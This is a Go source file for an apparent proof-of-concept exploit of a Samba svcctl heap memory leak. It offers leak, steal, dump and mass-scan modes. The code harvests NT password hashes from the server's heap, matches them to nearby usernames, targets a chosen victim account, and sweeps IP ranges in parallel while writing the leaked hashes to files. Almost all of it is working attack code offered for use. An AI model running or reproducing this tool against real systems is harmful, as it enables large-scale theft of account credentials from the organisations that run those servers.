package main

import (
	"bytes"
	"encoding/hex"
	"fmt"
	"os"
	"os/signal"
	"regexp"
	"strconv"
	"strings"
)

type options struct {
	mode         string
	server       string
	user         string
	password     string
	domain       string
	service      string
	offered      int
	out          string
	iters        int
	victim       string
	victimDomain string
	expect       string
	conns        int
	baseline     int
	stop         bool
	prime        string
	primeFile    string

	targets     []string
	listFile    string
	concurrency int
	timeout     string
	port        string
	retries     int
	resume      bool
	details     string
	hashesOut   string
	limit       int
	quiet       bool
}

const (
	sspLen = 36
)

var services = []string{"Spooler", "NETLOGON", "RemoteRegistry", "WINS"}

func usage() {
	fmt.Fprintf(os.Stderr, `CVE-2026-125632 Samba svcctl heap leak PoC (pure Go)

Usage:
  %s leak  <server> [options]
  %s steal <server> --victim <account> [options]
  %s dump  <server> [options]
  %s scan  <target|targets.txt> [scan options]
  %s mass  <target|targets.txt> [scan options]   (alias for scan)

Common options:
  -u, --user USER          SMB user (default: anonymous)
  -p, --password PASS
  -d, --domain DOMAIN
  -s, --service NAME       Spooler, NETLOGON, RemoteRegistry, WINS (default: Spooler)
      --offered N          reply buffer size (default: 8192, <= 8192)
  -o, --out FILE           leak/dump/steal: raw buffers; scan: vulnerable target list

leak:   -n, --iters N (default 1)
steal:  --victim NAME, --victim-domain DOMAIN, -n N (default 30), --conns N (default 3),
        --baseline N (default 2), --expect HEX, --stop
dump:   -n, --iters N (default 50, 0 = run until Ctrl-C), --conns N (default 3),
        --prime a,b, --prime-file FILE
scan:   -l, --list FILE      targets file ("-" for stdin; default: targets.txt if present)
        -c, --concurrency N  parallel probes (default 20)
        -t, --timeout SEC    per-target timeout, seconds or Go duration (default 10)
            --port PORT      default SMB port (default 445)
            --retries N      retry transient probe errors N times (default 0)
            --resume         skip targets already present in --out/--details and append
            --details FILE   write per-target TSV results
            --hashes-out FILE  write unique leaked NT hashes as TSV
            --limit N        cap number of targets after expansion
        -q, --quiet          only print vulnerable targets
        -o, --out FILE       vulnerable targets file (default: output.txt)

Targets may be host, host:port, IPv4 CIDR (192.168.1.0/24), IPv4 range
(192.168.1.10-20 or 192.168.1.10-192.168.1.20), or smb://host:port.
`, os.Args[0], os.Args[0], os.Args[0], os.Args[0], os.Args[0])
}

func parseArgs(args []string) (*options, error) {
	if len(args) < 1 {
		return nil, fmt.Errorf("missing mode")
	}
	if args[0] == "-h" || args[0] == "--help" {
		usage()
		os.Exit(0)
	}
	o := &options{
		mode:        args[0],
		service:     "Spooler",
		offered:     8192,
		conns:       3,
		baseline:    2,
		concurrency: 20,
		timeout:     "10",
		port:        "445",
	}
	switch o.mode {
	case "leak":
		o.iters = 1
	case "steal":
		o.iters = 30
	case "dump":
		o.iters = 50
	case "scan", "mass", "check":
		o.mode = "scan"
		o.out = "output.txt"
	default:
		return nil, fmt.Errorf("unknown mode %q", o.mode)
	}

	valueFlags := map[string]func(string){
		"-u": setStr(&o.user), "--user": setStr(&o.user),
		"-p": setStr(&o.password), "--password": setStr(&o.password),
		"-d": setStr(&o.domain), "--domain": setStr(&o.domain),
		"-s": setStr(&o.service), "--service": setStr(&o.service),
		"--offered": setInt(&o.offered), "-n": setInt(&o.iters), "--iters": setInt(&o.iters),
		"-o": setStr(&o.out), "--out": setStr(&o.out),
		"--victim": setStr(&o.victim), "--victim-domain": setStr(&o.victimDomain),
		"--expect": setStr(&o.expect), "--conns": setInt(&o.conns),
		"--baseline": setInt(&o.baseline), "--prime": setStr(&o.prime),
		"--prime-file": setStr(&o.primeFile),
		"-l":           setStr(&o.listFile), "--list": setStr(&o.listFile),
		"-c": setInt(&o.concurrency), "--concurrency": setInt(&o.concurrency), "--threads": setInt(&o.concurrency),
		"-t": setStr(&o.timeout), "--timeout": setStr(&o.timeout),
		"--port":       setStr(&o.port),
		"--retries":    setInt(&o.retries),
		"--details":    setStr(&o.details),
		"--hashes-out": setStr(&o.hashesOut), "--hash-out": setStr(&o.hashesOut),
		"--limit": setInt(&o.limit),
	}
	for i := 1; i < len(args); i++ {
		a := args[i]
		switch a {
		case "-h", "--help":
			usage()
			os.Exit(0)
		case "--stop":
			o.stop = true
			continue
		case "--resume":
			o.resume = true
			continue
		case "-q", "--quiet":
			o.quiet = true
			continue
		}
		name := a
		val := ""
		hasEq := false
		if idx := strings.Index(a, "="); idx > 0 && strings.HasPrefix(a, "-") {
			name = a[:idx]
			val = a[idx+1:]
			hasEq = true
		}
		if setter, ok := valueFlags[name]; ok {
			if !hasEq {
				if i+1 >= len(args) {
					return nil, fmt.Errorf("flag %s needs a value", name)
				}
				i++
				val = args[i]
			}
			setter(val)
			continue
		}
		if strings.HasPrefix(a, "-") {
			return nil, fmt.Errorf("unknown flag %s", a)
		}
		if o.mode == "scan" {
			o.targets = append(o.targets, a)
			continue
		}
		if o.server == "" {
			o.server = a
		} else {
			return nil, fmt.Errorf("unexpected argument %q", a)
		}
	}
	if o.mode == "scan" {
		if len(o.targets) == 0 && o.listFile == "" {
			if _, err := os.Stat("targets.txt"); err == nil {
				o.listFile = "targets.txt"
			} else {
				return nil, fmt.Errorf("missing targets (pass a target, use --list FILE, or create targets.txt)")
			}
		}
		if o.concurrency <= 0 {
			return nil, fmt.Errorf("--concurrency must be >= 1")
		}
		if o.retries < 0 {
			return nil, fmt.Errorf("--retries must be >= 0")
		}
		if o.limit < 0 {
			return nil, fmt.Errorf("--limit must be >= 0")
		}
	} else if o.server == "" {
		return nil, fmt.Errorf("missing server")
	}
	if o.mode == "steal" && o.victim == "" {
		return nil, fmt.Errorf("--victim is required for steal")
	}
	if o.offered <= 0 || o.offered > 8192 {
		return nil, fmt.Errorf("--offered must be between 1 and 8192")
	}
	return o, nil
}

func setStr(p *string) func(string) { return func(v string) { *p = v } }
func setInt(p *int) func(string) {
	return func(v string) {
		n, err := strconv.Atoi(v)
		if err != nil {
			fmt.Fprintf(os.Stderr, "invalid integer: %s\n", v)
			os.Exit(2)
		}
		*p = n
	}
}

func hexList(groups []uint32) string {
	parts := make([]string, len(groups))
	for i, g := range groups {
		parts[i] = fmt.Sprintf("'%#x'", g)
	}
	return "[" + strings.Join(parts, ", ") + "]"
}

func containsStr(list []string, v string) bool {
	for _, x := range list {
		if x == v {
			return true
		}
	}
	return false
}

// ---- leak mode ----

func doLeak(a *options) int {
	if !containsStr(services, a.service) {
		fmt.Fprintf(os.Stderr, "[-] unsupported service %q\n", a.service)
		return 1
	}
	conn, err := openLeakConn(a.server, a.user, a.password, a.domain, a.service)
	if err != nil {
		fmt.Fprintf(os.Stderr, "[-] connect failed: %v\n", err)
		return 1
	}
	defer conn.close()

	var out *os.File
	if a.out != "" {
		out, err = os.Create(a.out)
		if err != nil {
			fmt.Fprintf(os.Stderr, "[-] cannot open output: %v\n", err)
			return 1
		}
		defer out.Close()
	}

	totalNZ := 0
	for i := 0; i < a.iters; i++ {
		buf, needed, errcode, err := conn.leakOnce(a.offered)
		if err != nil {
			fmt.Fprintf(os.Stderr, "[-] leak failed: %v\n", err)
			return 1
		}
		tail := buf
		if len(tail) > sspLen {
			tail = tail[sspLen:]
		} else {
			tail = nil
		}
		nz := 0
		for _, b := range tail {
			if b != 0 {
				nz++
			}
		}
		totalNZ += nz
		fmt.Printf("[%d] service=%s returned=%d needed=%d err=0x%08x nonzero_after_struct=%d\n",
			i, a.service, len(buf), needed, errcode, nz)
		if i == 0 {
			ssp := buf
			if len(ssp) > sspLen {
				ssp = ssp[:sspLen]
			}
			fmt.Printf("    SERVICE_STATUS_PROCESS : %s\n", hex.EncodeToString(ssp))
			first := 96
			if len(tail) < first {
				first = len(tail)
			}
			fmt.Printf("    heap tail (first 96B)  : %s\n", hex.EncodeToString(tail[:first]))
		}
		if out != nil {
			out.Write(buf)
		}
	}
	if totalNZ > 0 {
		fmt.Printf("\nVULNERABLE - %d non-zero bytes leaked past the 36-byte structure\n", totalNZ)
		return 0
	}
	fmt.Printf("\nNOT LEAKING (patched / zeroed) - 0 non-zero bytes leaked past the 36-byte structure\n")
	return 1
}

// ---- hash extraction ----

var (
	domainRe = regexp.MustCompile(`[A-Z][A-Z0-9_-]{3,19}`)
	nameRe   = regexp.MustCompile(`[A-Za-z0-9_.$-]{1,20}`)
)

func extractSamrNTHashes(buf []byte) [][]byte {
	marker := []byte{0x01, 0x02, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x10, 0x00, 0x00, 0x00}
	var out [][]byte
	i := 0
	for {
		j := bytes.Index(buf[i:], marker)
		if j < 0 {
			break
		}
		j += i
		start := j + len(marker)
		if start+16 <= len(buf) {
			h := buf[start : start+16]
			if !bytes.Equal(h, make([]byte, 16)) {
				out = append(out, append([]byte(nil), h...))
			}
		}
		i = j + 1
	}
	return out
}

func isASCIIUpper(s string) bool {
	hasCased := false
	for i := 0; i < len(s); i++ {
		c := s[i]
		if c >= 'a' && c <= 'z' {
			return false
		}
		if c >= 'A' && c <= 'Z' {
			hasCased = true
		}
	}
	return hasCased
}

func usernameNear(buf []byte, off int, win int) string {
	lo := off - win
	if lo < 0 {
		lo = 0
	}
	hi := off + win
	if hi > len(buf) {
		hi = len(buf)
	}
	seg := buf[lo:hi]
	// Work with a latin-1 => byte-preserving string (all patterns are ASCII).
	s := string(seg)
	best := ""
	bestD := 1 << 30
	for _, m := range domainRe.FindAllStringIndex(s, -1) {
		preStart := m[0] - 24
		if preStart < 0 {
			preStart = 0
		}
		pre := s[preStart:m[0]]
		names := nameRe.FindAllString(pre, -1)
		if len(names) == 0 {
			continue
		}
		nm := names[len(names)-1]
		if (isASCIIUpper(nm) && len(nm) > 8) || strings.Contains(nm, "/") || strings.Contains(nm, ".") {
			continue
		}
		d := lo + m[0] - off
		if d < 0 {
			d = -d
		}
		if d < bestD {
			best = nm
			bestD = d
		}
	}
	return best
}

func printHexHash(h []byte) string {
	return hex.EncodeToString(h)
}

// ---- steal mode ----

func doSteal(a *options) int {
	if !containsStr(services, a.service) {
		fmt.Fprintf(os.Stderr, "[-] unsupported service %q\n", a.service)
		return 1
	}
	hexToBytes := map[string]bool{}
	if a.expect != "" {
		if _, err := hex.DecodeString(a.expect); err != nil {
			fmt.Fprintf(os.Stderr, "[-] invalid --expect hex: %v\n", err)
			return 1
		}
	}

	conns := make([]*LeakConn, 0, a.conns)
	defer func() {
		for _, c := range conns {
			c.close()
		}
	}()
	for i := 0; i < a.conns; i++ {
		c, err := openLeakConn(a.server, a.user, a.password, a.domain, a.service)
		if err != nil {
			fmt.Fprintf(os.Stderr, "[-] opening leak connection %d failed: %v\n", i, err)
			return 1
		}
		conns = append(conns, c)
	}
	for _, c := range conns {
		_, _, _, _ = c.leakOnce(a.offered)
	}
	groups := make([]uint32, len(conns))
	for i, c := range conns {
		groups[i] = c.assocGroup
	}
	fmt.Printf("leak connections on assoc groups: %s\n", hexList(groups))

	var out *os.File
	var err error
	if a.out != "" {
		out, err = os.Create(a.out)
		if err != nil {
			fmt.Fprintf(os.Stderr, "[-] cannot open output: %v\n", err)
			return 1
		}
		defer out.Close()
	}

	baseline := map[string]bool{}
	for b := 0; b < a.baseline; b++ {
		for _, c := range conns {
			buf, _, _, err := c.leakOnce(a.offered)
			if err != nil {
				fmt.Fprintf(os.Stderr, "[-] baseline leak failed: %v\n", err)
				return 1
			}
			if out != nil {
				out.Write(buf)
			}
			for _, h := range extractSamrNTHashes(buf) {
				baseline[printHexHash(h)] = true
			}
		}
	}
	fmt.Printf("baseline NT hashes already present: %d\n", len(baseline))

	stolen := map[string]bool{}
	var stolenOrder []string
	checkBuf := func(buf []byte, label string) {
		if out != nil {
			out.Write(buf)
		}
		for _, h := range extractSamrNTHashes(buf) {
			hx := printHexHash(h)
			if !baseline[hx] && !stolen[hx] {
				stolen[hx] = true
				stolenOrder = append(stolenOrder, hx)
				fmt.Printf("%s NEW NT hash (attributed to %s): %s\n", label, a.victim, hx)
			}
		}
	}
	for i := 0; i < a.iters; i++ {
		prime(a.server, a.user, a.password, a.domain, a.victim, a.victimDomain, groups[i%len(conns)])
		stopNow := false
		for ci, c := range conns {
			buf, _, _, err := c.leakOnce(a.offered)
			if err != nil {
				fmt.Fprintf(os.Stderr, "[-] leak failed: %v\n", err)
				return 1
			}
			checkBuf(buf, fmt.Sprintf("[iter %d conn %d]", i, ci))
			if len(stolen) > 0 && a.stop {
				stopNow = true
				break
			}
		}
		if stopNow {
			break
		}
		// Fresh connection churn so the newly-primed NTOWF lands in a heap
		// chunk that a fresh leak buffer can reclaim.
		if fresh, ferr := openLeakConn(a.server, a.user, a.password, a.domain, a.service); ferr == nil {
			label := fmt.Sprintf("[iter %d churn]", i)
			if buf, _, _, lerr := fresh.leakOnce(a.offered); lerr == nil {
				checkBuf(buf, label)
			}
			if !(len(stolen) > 0 && a.stop) {
				prime(a.server, a.user, a.password, a.domain, a.victim, a.victimDomain, fresh.assocGroup)
				if buf, _, _, lerr := fresh.leakOnce(a.offered); lerr == nil {
					checkBuf(buf, label)
				}
			}
			fresh.close()
		}
		if len(stolen) > 0 && a.stop {
			break
		}
	}
	if len(stolen) == 0 {
		fmt.Printf("\nno new NT hash appeared after priming %s (try more -n / --conns).\n", a.victim)
		return 1
	}
	fmt.Printf("\nstolen NT hash(es) for %s: %s\n", a.victim, strings.Join(stolenOrder, ", "))
	if a.expect != "" {
		ok := stolen[a.expect]
		if ok {
			fmt.Printf("lab self-check: expected %s -> MATCH\n", a.expect)
			return 0
		}
		fmt.Printf("lab self-check: expected %s -> NOT in stolen set\n", a.expect)
		return 1
	}
	_ = hexToBytes
	return 0
}

// ---- dump mode ----

type hashEntry struct {
	hash string
	user string
}

func doDump(a *options) int {
	if !containsStr(services, a.service) {
		fmt.Fprintf(os.Stderr, "[-] unsupported service %q\n", a.service)
		return 1
	}
	primelist := []string{}
	if a.prime != "" {
		for _, p := range strings.Split(a.prime, ",") {
			if p != "" {
				primelist = append(primelist, p)
			}
		}
	}
	if a.primeFile != "" {
		data, err := os.ReadFile(a.primeFile)
		if err != nil {
			fmt.Fprintf(os.Stderr, "[-] cannot read --prime-file: %v\n", err)
			return 1
		}
		for _, ln := range strings.Split(string(data), "\n") {
			fields := strings.Fields(ln)
			if len(fields) > 0 {
				primelist = append(primelist, fields[0])
			}
		}
	}

	conns := make([]*LeakConn, 0, a.conns)
	defer func() {
		for _, c := range conns {
			c.close()
		}
	}()
	for i := 0; i < a.conns; i++ {
		c, err := openLeakConn(a.server, a.user, a.password, a.domain, a.service)
		if err != nil {
			fmt.Fprintf(os.Stderr, "[-] opening leak connection %d failed: %v\n", i, err)
			return 1
		}
		conns = append(conns, c)
	}
	for _, c := range conns {
		_, _, _, _ = c.leakOnce(a.offered)
	}
	groups := make([]uint32, len(conns))
	for i, c := range conns {
		groups[i] = c.assocGroup
	}
	priming := ""
	if len(primelist) > 0 {
		priming = "; priming " + strings.Join(primelist, ",")
	}
	fmt.Printf("dumping heap of rpcd_classic via svcctl (%d conns, assoc groups %s)%s\n",
		a.conns, hexList(groups), priming)

	var out *os.File
	var err error
	if a.out != "" {
		out, err = os.Create(a.out)
		if err != nil {
			fmt.Fprintf(os.Stderr, "[-] cannot open output: %v\n", err)
			return 1
		}
		defer out.Close()
	}

	seen := map[string]bool{}
	var order []hashEntry
	interrupted := false
	sigCh := make(chan os.Signal, 1)
	signal.Notify(sigCh, os.Interrupt)
	defer signal.Stop(sigCh)

	handleBuf := func(buf []byte, label string) {
		if out != nil {
			out.Write(buf)
		}
		for _, h := range extractSamrNTHashes(buf) {
			hx := printHexHash(h)
			if !seen[hx] {
				seen[hx] = true
				who := usernameNear(buf, bytes.Index(buf, h), 352)
				order = append(order, hashEntry{hash: hx, user: who})
				fmt.Printf("%s NT hash: %s  user=%s\n", label, hx, whoOrQuestion(who))
			}
		}
	}

	for i := 0; a.iters == 0 || i < a.iters; i++ {
		select {
		case <-sigCh:
			interrupted = true
		default:
		}
		if interrupted {
			break
		}
		if len(primelist) > 0 {
			prime(a.server, a.user, a.password, a.domain, primelist[i%len(primelist)], a.victimDomain, groups[i%len(conns)])
		}
		for ci, c := range conns {
			buf, _, _, err := c.leakOnce(a.offered)
			if err != nil {
				fmt.Fprintf(os.Stderr, "[-] leak failed: %v\n", err)
				interrupted = true
				break
			}
			handleBuf(buf, fmt.Sprintf("[iter %d conn %d]", i, ci))
		}
		if interrupted {
			break
		}
		// Fresh connection churn: a brand new leak buffer can reclaim a
		// recently-freed chunk holding the just-primed passdb record, which
		// fixed connections (reusing the same talloc buffer) do not.
		if fresh, ferr := openLeakConn(a.server, a.user, a.password, a.domain, a.service); ferr == nil {
			label := fmt.Sprintf("[iter %d churn]", i)
			if buf, _, _, lerr := fresh.leakOnce(a.offered); lerr == nil {
				handleBuf(buf, label)
			}
			if len(primelist) > 0 {
				prime(a.server, a.user, a.password, a.domain, primelist[i%len(primelist)], a.victimDomain, fresh.assocGroup)
				if buf, _, _, lerr := fresh.leakOnce(a.offered); lerr == nil {
					handleBuf(buf, label)
				}
			}
			fresh.close()
		}
	}
	if interrupted {
		fmt.Println("\n(interrupted)")
	}
	fmt.Printf("\n=== %d unique NT hash(es) seen in the heap ===\n", len(order))
	for _, e := range order {
		fmt.Printf("  %-16s %s\n", whoOrQuestion(e.user), e.hash)
	}
	if len(order) > 0 {
		return 0
	}
	return 1
}

func whoOrQuestion(s string) string {
	if s == "" {
		return "?"
	}
	return s
}

func main() {
	a, err := parseArgs(os.Args[1:])
	if err != nil {
		fmt.Fprintf(os.Stderr, "[-] %v\n", err)
		usage()
		os.Exit(2)
	}
	var code int
	switch a.mode {
	case "leak":
		code = doLeak(a)
	case "steal":
		code = doSteal(a)
	case "dump":
		code = doDump(a)
	case "scan":
		code = doScan(a)
	}
	os.Exit(code)
}
